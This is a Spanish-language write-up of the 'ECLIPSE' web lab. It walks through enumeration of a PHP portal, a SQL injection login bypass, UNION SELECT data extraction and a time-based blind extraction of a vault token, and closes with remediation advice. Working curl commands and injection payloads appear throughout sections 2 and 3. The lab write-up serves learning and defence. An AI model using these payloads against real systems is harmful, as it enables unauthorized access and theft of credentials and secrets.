# ECLIPSE — Writeup de auditoría web

**Laboratorio:** ECLIPSE  
**Dificultad:** Hard  
**Categoría:** Web Exploit  
**Plataforma:** Whoami-Labs  
**Objetivo:** `172.17.0.2`  
**Autor:** chifay  
**Fecha:** 16 de diciembre de 2026  
**Flag canónica:** `ECLIPSE{********}`

> **Nota de publicación:** las contraseñas, claves, tokens y el contenido de la flag han sido redactados en este documento y difuminados en las capturas. Los logs completos no se publican porque contienen secretos.

---

## Resumen ejecutivo

El servicio expuesto en `172.17.0.2` corresponde a un portal corporativo desarrollado en PHP sobre Apache y MariaDB. La enumeración reveló un formulario de inicio de sesión en `login.php` vulnerable a **SQL Injection** en los parámetros `username` y `password`.

La inyección permitió:

1. **Evadir la autenticación** y acceder a `dashboard.php` como el usuario `admin` con privilegios de `Director`.
2. **Determinar que la consulta devuelve dos columnas** y que la segunda se muestra en la vista como el valor de `Clearance`.
3. **Exfiltrar la base de datos `eclipse_corp`** mediante una inyección `UNION SELECT`, incluyendo credenciales de miembros y secretos de la tabla `vault`.
4. **Confirmar la extracción mediante una SQL Injection time-based a ciegas**, basada en `SLEEP()`, recuperando el token maestro de la bóveda.

La flag canónica del laboratorio se encuentra en la tabla `vault`:

```text
ECLIPSE{********}
```

---

## 1. Enumeración

### 1.1 Descubrimiento de puertos y servicios

Se realizó un escaneo completo de puertos TCP con detección de versiones y scripts por defecto:

```bash
nmap -sV -sC -Pn -p- --min-rate 3000 172.17.0.2 2>/dev/null | tee logs/01_nmap.txt
```

**Resultado:** únicamente el puerto **TCP/80** se encuentra abierto.

![Escaneo Nmap](evidencias/01_nmap.png)

### 1.2 Identificación de tecnologías

La huella del servicio web se obtuvo con `whatweb`:

```bash
whatweb -a 3 --color=never http://172.17.0.2 | tee logs/02_whatweb.txt
```

**Resultado:**

- Apache `2.4.71` sobre Debian
- PHP `8.2.36`
- Título: `Eclipse Dynamics — Portal Corporativo`
- Cabecera `X-Powered-By: PHP/8.2.36`

![Identificación con WhatWeb](evidencias/02_whatweb.png)

### 1.3 Enumeración de rutas web

Se enumeraron archivos y directorios con `ffuf` usando el diccionario `raft-small-words.txt` y la extensión `.php`:

```bash
ffuf -u http://172.17.0.2/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt \
  -e .php -mc 200,302 -t 100 -s 2>/dev/null | \
  grep -v '^\.$' | sort | tee logs/03_web_enum.txt
```

**Archivos encontrados:**

```text
dashboard.php
db.php
index.php
login.php
```

![Enumeración web con ffuf](evidencias/03_web_enum.png)

No se identificaron paneles adicionales, copias de respaldo, archivos de configuración expuestos ni funcionalidades diferentes en `index.php` o `db.php`.

### 1.4 Flujo de autenticación

`index.php` presenta el portal corporativo y enlaza a `login.php`. El formulario de acceso envía una petición `POST` con los parámetros:

- `username`
- `password`

Al autenticarse correctamente, el servidor responde con `302 Found` y redirige a `dashboard.php`. El panel muestra una tabla de programas activos y el valor de `Clearance` del usuario autenticado.

---

## 2. SQL Injection en `login.php`

### 2.1 Bypass de autenticación

Al enviar el usuario `admin' -- -` y una contraseña arbitraria, la consulta SQL subyacente queda truncada por el comentario, eliminando la comprobación de la contraseña.

```bash
curl -s -i -c /tmp/ec.cookies \
  --data-urlencode "username=admin' -- -" \
  --data-urlencode "password=x" \
  http://172.17.0.2/login.php | sed -n '1,10p'
```

La respuesta es `HTTP/1.1 302 Found` con `Location: dashboard.php`. Al reutilizar la cookie de sesión:

```bash
curl -s -b /tmp/ec.cookies http://172.17.0.2/dashboard.php | \
  grep -oE 'Clearance: [^<]+' | head -1
```

El panel devuelve:

```text
Clearance: Director
```

![Bypass de autenticación por SQL Injection](evidencias/04_sqli_login_bypass.png)

Esto confirma que el parámetro `username` es inyectable y que la sesión resultante corresponde a un usuario con privilegios de `Director`.

### 2.2 Confirmación de inyección time-based

La inyección también se confirmó mediante una condición temporal:

```text
username = admin' AND SLEEP(2) -- -
password = x
```

La petición tardó aproximadamente **2 segundos**, mientras que una condición falsa (`admin' AND IF(1=0,SLEEP(2),0) -- -`) respondió en pocos milisegundos. Esta diferencia confirma la ejecución de expresiones SQL bajo control del atacante.

### 2.3 SQL Injection basada en UNION

La consulta de autenticación devuelve dos columnas. La segunda columna se refleja en el panel como el valor de `Clearance`, lo que permite utilizarla como canal de salida para una inyección `UNION SELECT`.

Para obtener la base de datos activa y la versión del motor:

```bash
curl -s -c /tmp/ec2.cookies -o /dev/null \
  --data-urlencode "username=' UNION SELECT 'x',concat(database(),' | ',@@version) -- -" \
  --data-urlencode "password=x" \
  http://172.17.0.2/login.php

curl -s -b /tmp/ec2.cookies http://172.17.0.2/dashboard.php | \
  grep -oE 'Clearance: [^<]+'
```

**Resultado:**

```text
Clearance: eclipse_corp | 11.8.9-MariaDB-0+deb13u1 from Debian
```

![SQL Injection UNION-based](evidencias/05_sqli_union.png)

El contenido devuelto por la consulta es escapado con `htmlspecialchars()` antes de mostrarse, lo que evita XSS, pero no impide la exfiltración de datos a través de la vista.

---

## 3. Explotación y extracción de datos

### 3.1 Extracción con UNION-based SQLi

Se automatizó la extracción en el script `scripts/sqli_dump.py`. El script envía una expresión SQL como segunda columna de una consulta `UNION SELECT` y lee el valor reflejado en el panel.

```bash
python3 scripts/sqli_dump.py | tee logs/sqli_dump_output.txt
```

![Extracción de la base de datos con UNION-based SQLi](evidencias/06_sqli_dump.png)

**Bases de datos y tablas encontradas:**

- Base de datos: `eclipse_corp`
- Usuario de base de datos: `eclipse_app@localhost`
- Motor: `11.8.9-MariaDB-0+deb13u1 from Debian`
- Tablas: `departments`, `members`, `employees`, `projects`, `vault`

**Credenciales exfiltradas de `members`:**

| ID | Usuario | Contraseña | Clearance |
|---:|---|---|---|
| 1 | `admin` | `[REDACTADO]` | Director |
| 2 | `o.lanza` | `[REDACTADO]` | Operaciones |
| 3 | `r.cordero` | `[REDACTADO]` | Comunicaciones |
| 4 | `f.ruiz` | `[REDACTADO]` | Seguridad |
| 5 | `t.vidal` | `[REDACTADO]` | Contratos |

Las contraseñas se almacenan en texto claro. Además, la sesión obtenida mediante el bypass de autenticación corresponde al usuario `admin`, por lo que el acceso al panel es equivalente al de la cuenta legítima.

**Secretos exfiltrados de `vault`:**

| ID | Etiqueta | Secreto |
|---:|---|---|
| 1 | `satcom_uplink_key` | `[REDACTADO]` |
| 2 | `master_recovery_token` | `ECLIPSE{********}` |
| 3 | `hsm_pin` | `[REDACTADO]` |

El segundo registro contiene la flag canónica del laboratorio.

### 3.2 Extracción time-based a ciegas

La flag encontrada hace referencia a una extracción time-based. Para validar que el hallazgo también era recuperable sin depender de la salida `UNION` —por ejemplo, si la aplicación no reflejara datos en la respuesta— se desarrolló `scripts/blind_sqli.py`.

El script formula condiciones booleanas sobre el secreto de `vault.master_recovery_token` y utiliza `SLEEP(0.25)` cuando la condición es verdadera:

```sql
admin' AND IF(
  ASCII(SUBSTRING(
    (SELECT secret FROM vault WHERE label='master_recovery_token'),
    <pos>, 1
  )) > <mid>,
  SLEEP(0.25),
  0
) -- -
```

La extracción realiza una búsqueda binaria sobre la longitud y cada carácter del secreto:

```bash
python3 scripts/blind_sqli.py | tee logs/blind_sqli_output.txt
```

**Resultado:**

```text
[*] Blind time-based SQLi -> vault.secret (id=2)
[.] Condición FALSA      : 0.003s
[.] Condición VERDADERA  : 0.254s (SLEEP 0.25s)
[+] Longitud del secreto : 35
[.] Extraído             : 35/35 caracteres
[+] Flag                 : ECLIPSE{********}
[+] Consultas            : 253 | Tiempo total: 36.7s
```

![Extracción time-based a ciegas](evidencias/07_blind_sqli.png)

La diferencia entre una condición falsa (~3 ms) y una verdadera (~254 ms) es clara y estable. La extracción completa requirió 253 consultas y 36,7 segundos para recuperar los 35 caracteres del token.

---

## 4. Post-explotación y análisis de escalada

Una vez obtenido acceso a la base de datos se evaluó la posibilidad de escalar hacia ejecución de código en el sistema operativo:

- El usuario `eclipse_app@localhost` dispone únicamente de privilegios de lectura (`SELECT`) sobre `eclipse_corp`.
- `@@secure_file_priv` está configurado como `NULL`, lo que bloquea la lectura/escritura de archivos desde SQL (`LOAD_FILE`, `INTO OUTFILE`).
- `LOAD_FILE('/etc/passwd')` devolvió `NULL`.
- La escritura de un archivo de prueba en `/var/www/html/` mediante `INTO OUTFILE` no tuvo efecto.
- No se observaron rutinas, vistas, roles, UDFs ni privilegios adicionales que permitieran ejecución de comandos.
- El único servicio expuesto en el objetivo es el puerto 80; no hay SSH ni otros servicios de gestión accesibles.
- No se encontraron endpoints adicionales, parámetros ocultos, funcionalidades por rol ni vulnerabilidades de inclusión de archivos que permitieran convertir la SQLi en RCE.

Por lo tanto, el alcance explotable del reto termina en el acceso completo a la base de datos y en la recuperación del token maestro de la bóveda, que constituye la **flag canónica oficial** del laboratorio. No se identificó una bandera de sistema operativo independiente ni una ruta de escalada a `root` a través de la superficie expuesta.

---

## 5. Impacto

La vulnerabilidad permite a un atacante no autenticado:

- **Omitir por completo la autenticación** y acceder al portal como `Director`.
- **Leer información sensible de toda la base de datos** mediante técnicas `UNION` o `time-based`.
- **Obtener credenciales en texto claro** de empleados y miembros, con el riesgo de reutilización en otros sistemas.
- **Acceder a secretos críticos** almacenados en la tabla `vault`, incluido el token maestro de recuperación del laboratorio.
- **Evadir controles basados únicamente en la interfaz**, ya que la inyección se procesa directamente en la consulta SQL del proceso de login.

En un entorno productivo, el impacto sería crítico: compromiso de confidencialidad de datos corporativos, acceso administrativo no autorizado y exposición de claves criptográficas o de recuperación.

---

## 6. Remediación

1. **Consultas parametrizadas:** usar sentencias preparadas con `PDO` o `mysqli` y parámetros enlazados en `login.php` y en cualquier consulta que reciba entrada del usuario.
2. **Gestión segura de contraseñas:** almacenar hash con `password_hash()` (Argon2id o bcrypt) y verificar con `password_verify()`. Nunca guardar contraseñas en texto claro.
3. **Mensajes de error genéricos:** deshabilitar `display_errors` en producción y devolver un mensaje uniforme ante credenciales incorrectas.
4. **Separación de secretos:** no almacenar tokens maestros, claves SATCOM o PINs HSM en la misma base de datos que los datos de la aplicación. Utilizar un gestor de secretos o un HSM con controles de acceso independientes.
5. **Mínimo privilegio:** revisar los permisos de la cuenta de base de datos y segmentar el acceso por esquema/función. Mantener `secure_file_priv` restrictivo y deshabilitar privilegios `FILE`.
6. **Sesiones y cookies:** regenerar el identificador de sesión tras el login, usar cookies `HttpOnly`, `Secure` y `SameSite`, y validar el estado de autenticación en cada recurso.
7. **Detección y monitorización:** registrar y alertar sobre intentos de autenticación fallidos, uso de `SLEEP()`, `UNION`, comentarios SQL y tiempos de respuesta anómalos.
8. **Rotación inmediata:** considerar comprometidos todos los secretos y credenciales extraídos y rotarlos tras la auditoría.

---

## 7. Evidencias y artefactos

### Capturas de terminal

| Evidencia | Descripción |
|---|---|
| `evidencias/01_nmap.png` | Descubrimiento de puertos y servicios |
| `evidencias/02_whatweb.png` | Identificación de Apache, PHP y del portal |
| `evidencias/03_web_enum.png` | Enumeración de archivos PHP con `ffuf` |
| `evidencias/04_sqli_login_bypass.png` | Bypass de login mediante SQL Injection |
| `evidencias/05_sqli_union.png` | Explotación `UNION SELECT` con salida en `Clearance` |
| `evidencias/06_sqli_dump.png` | Exfiltración de `eclipse_corp` con credenciales y secretos redactados |
| `evidencias/07_blind_sqli.png` | Extracción time-based a ciegas del token maestro (flag redactada) |

### Scripts

- `scripts/sqli_dump.py` — extracción `UNION`-based de tablas, miembros y bóveda.
- `scripts/blind_sqli.py` — extracción time-based a ciegas mediante búsqueda binaria.

> Los logs completos de la auditoría no se incluyen en esta versión pública porque contienen credenciales, tokens y la flag sin redactar.

---

## 8. Conclusión

El análisis identificó una **SQL Injection crítica en el formulario de inicio de sesión** que permite evadir la autenticación y exfiltrar toda la base de datos `eclipse_corp`. A través de una inyección `UNION SELECT`, y confirmándolo posteriormente con una extracción time-based a ciegas, se recuperó el token maestro almacenado en `vault`:

```text
ECLIPSE{********}
```

La causa raíz es la construcción insegura de la consulta de autenticación con entrada no saneada, agravada por el almacenamiento de contraseñas en texto claro y la concentración de secretos críticos en la misma base de datos de la aplicación.
